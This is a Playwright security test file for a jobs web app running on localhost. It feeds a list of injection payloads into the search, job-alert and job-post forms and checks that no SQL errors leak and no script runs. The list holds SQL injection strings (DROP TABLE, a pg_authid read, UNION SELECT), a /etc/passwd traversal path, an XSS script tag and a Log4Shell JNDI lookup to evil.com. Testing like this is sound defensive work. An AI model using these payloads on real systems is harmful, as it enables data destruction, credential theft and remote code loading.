/**
 * Jobs Module SQL Injection Penetration Test
 * Feeds malicious payloads into job search, alert forms, and job posting fields
 * to verify that frontend sanitization + backend RPC parameterization rejects them.
 *
 * Run (strict mode recommended):
 *   JOBS_E2E_STRICT=true npx playwright test tests/e2e/jobs-sql-injection-pen-test.spec.ts
 */

import { test, expect } from '@playwright/test';

const BASE_URL = 'http://localhost:3000';
const STRICT = process.env.JOBS_E2E_STRICT === 'true';

const ALUMNI_EMAIL = process.env.ALUMNI_TEST_EMAIL || '';
const ALUMNI_PASSWORD = process.env.ALUMNI_TEST_PASSWORD || '';
const EMPLOYER_EMAIL = process.env.EMPLOYER_TEST_EMAIL || '';
const EMPLOYER_PASSWORD = process.env.EMPLOYER_TEST_PASSWORD || '';
const HAS_ALUMNI_CREDS = !!(ALUMNI_EMAIL && ALUMNI_PASSWORD);
const HAS_EMPLOYER_CREDS = !!(EMPLOYER_EMAIL && EMPLOYER_PASSWORD);

const SQL_PAYLOADS = [
  "' OR '1'='1",
  "'; DROP TABLE jobs; --",
  "1; SELECT * FROM pg_authid --",
  "<script>alert('xss')</script>",
  "../../../../etc/passwd",
  " UNION SELECT null, null, null --",
  "${jndi:ldap://evil.com}",
];

async function login(page: any, email: string, password: string) {
  await page.goto(`${BASE_URL}/login?test-mode=1`);
  await page.waitForLoadState('networkidle');
  await page.locator('input[type="email"]').first().fill(email);
  await page.locator('input[type="password"]').first().fill(password);
  await page.locator('button[type="submit"]').first().click();
  await page.waitForURL((url: URL) => !url.pathname.includes('login'), { timeout: 10000 });
}

async function logout(page: any) {
  await page.evaluate(() => {
    localStorage.clear();
    sessionStorage.clear();
    document.cookie.split(';').forEach((cookie) => {
      const [name] = cookie.split('=');
      document.cookie = `${name.trim()}=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/;`;
    });
  });
}

test.describe('A. Search SQL Injection', () => {
  test.setTimeout(30000);
  test.skip(!HAS_ALUMNI_CREDS && !STRICT, 'Missing ALUMNI_TEST_EMAIL');

  test.beforeEach(async ({ page }) => {
    if (STRICT && !HAS_ALUMNI_CREDS) throw new Error('Missing alumni creds');
    await login(page, ALUMNI_EMAIL, ALUMNI_PASSWORD);
  });
  test.afterEach(async ({ page }) => await logout(page));

  for (const payload of SQL_PAYLOADS) {
    test(`search rejects payload: ${payload.slice(0, 30)}...`, async ({ page }) => {
      await page.goto(`${BASE_URL}/jobs`);
      await page.waitForLoadState('networkidle');

      const searchInput = page.locator('input[placeholder*="Search"], input[type="search"]').first();
      await expect(searchInput).toBeVisible();
      await searchInput.fill(payload);
      await page.waitForTimeout(800); // allow debounce + request

      // Page must not crash, must not show raw SQL, must not redirect to error page
      const url = page.url();
      expect(url).toContain('/jobs');

      const bodyText = (await page.locator('body').textContent()) || '';
      const hasSqlLeak = /syntax error|unrecognized token|SQL|pg_authid|drop table/i.test(bodyText);
      expect(hasSqlLeak).toBe(false);
    });
  }
});

test.describe('B. Job Alert SQL Injection', () => {
  test.setTimeout(30000);
  test.skip(!HAS_ALUMNI_CREDS && !STRICT, 'Missing ALUMNI_TEST_EMAIL');

  test.beforeEach(async ({ page }) => {
    if (STRICT && !HAS_ALUMNI_CREDS) throw new Error('Missing alumni creds');
    await login(page, ALUMNI_EMAIL, ALUMNI_PASSWORD);
  });
  test.afterEach(async ({ page }) => await logout(page));

  for (const payload of SQL_PAYLOADS) {
    test(`alert name rejects payload: ${payload.slice(0, 30)}...`, async ({ page }) => {
      await page.goto(`${BASE_URL}/jobs/alerts`);
      await page.waitForLoadState('networkidle');

      const createBtn = page.locator('button:has-text("Create Alert")').first();
      if ((await createBtn.count()) === 0) {
        test.skip(true, 'Create Alert button not found');
        return;
      }
      await createBtn.click();
      await page.waitForTimeout(300);

      await page.locator('input[name="alert_name"]:visible').first().fill(payload);
      await page.locator('input[name="keywords"]:visible').first().fill('test');

      const submitBtn = page.locator('div.z-50 button[type="submit"]:visible').first();
      await submitBtn.click();
      await page.waitForTimeout(1500);

      // Should NOT see a raw SQL error or crash
      const bodyText = (await page.locator('body').textContent()) || '';
      const hasSqlLeak = /syntax error|unrecognized token|SQL|pg_authid/i.test(bodyText);
      expect(hasSqlLeak).toBe(false);
    });
  }
});

test.describe('C. Job Post SQL Injection', () => {
  test.setTimeout(30000);
  test.skip(!HAS_EMPLOYER_CREDS && !STRICT, 'Missing EMPLOYER_TEST_EMAIL');

  test.beforeEach(async ({ page }) => {
    if (STRICT && !HAS_EMPLOYER_CREDS) throw new Error('Missing employer creds');
    await login(page, EMPLOYER_EMAIL, EMPLOYER_PASSWORD);
  });
  test.afterEach(async ({ page }) => await logout(page));

  for (const payload of SQL_PAYLOADS) {
    test(`job title rejects payload: ${payload.slice(0, 30)}...`, async ({ page }) => {
      await page.goto(`${BASE_URL}/jobs/post`);
      await page.waitForLoadState('networkidle');

      const url = page.url();
      if (!url.includes('/jobs/post')) {
        test.skip(true, 'Employer may not be approved to post jobs');
        return;
      }

      const titleInput = page.locator('input[name="title"], input[placeholder*="Title"]').first();
      if ((await titleInput.count()) === 0) {
        test.skip(true, 'Job post form not found');
        return;
      }

      await titleInput.fill(payload);
      const descInput = page.locator('textarea[name="description"], textarea').first();
      await descInput.fill('Test description');

      // Try to submit
      const submitBtn = page.locator('button[type="submit"]').first();
      await submitBtn.click();
      await page.waitForTimeout(1500);

      const bodyText = (await page.locator('body').textContent()) || '';
      const hasSqlLeak = /syntax error|unrecognized token|SQL|pg_authid|drop table/i.test(bodyText);
      expect(hasSqlLeak).toBe(false);
    });
  }
});

test.describe('D. XSS payload in search renders safely', () => {
  test.setTimeout(30000);
  test.skip(!HAS_ALUMNI_CREDS && !STRICT, 'Missing ALUMNI_TEST_EMAIL');

  test.beforeEach(async ({ page }) => {
    if (STRICT && !HAS_ALUMNI_CREDS) throw new Error('Missing alumni creds');
    await login(page, ALUMNI_EMAIL, ALUMNI_PASSWORD);
  });
  test.afterEach(async ({ page }) => await logout(page));

  test('script tag in search does not execute', async ({ page }) => {
    await page.goto(`${BASE_URL}/jobs`);
    await page.waitForLoadState('networkidle');

    const searchInput = page.locator('input[placeholder*="Search"], input[type="search"]').first();
    await searchInput.fill('<script>window.XSS_TEST_FLAG=1</script>');
    await page.waitForTimeout(800);

    const xssFlag = await page.evaluate(() => (window as any).XSS_TEST_FLAG);
    expect(xssFlag).toBeUndefined();
  });
});
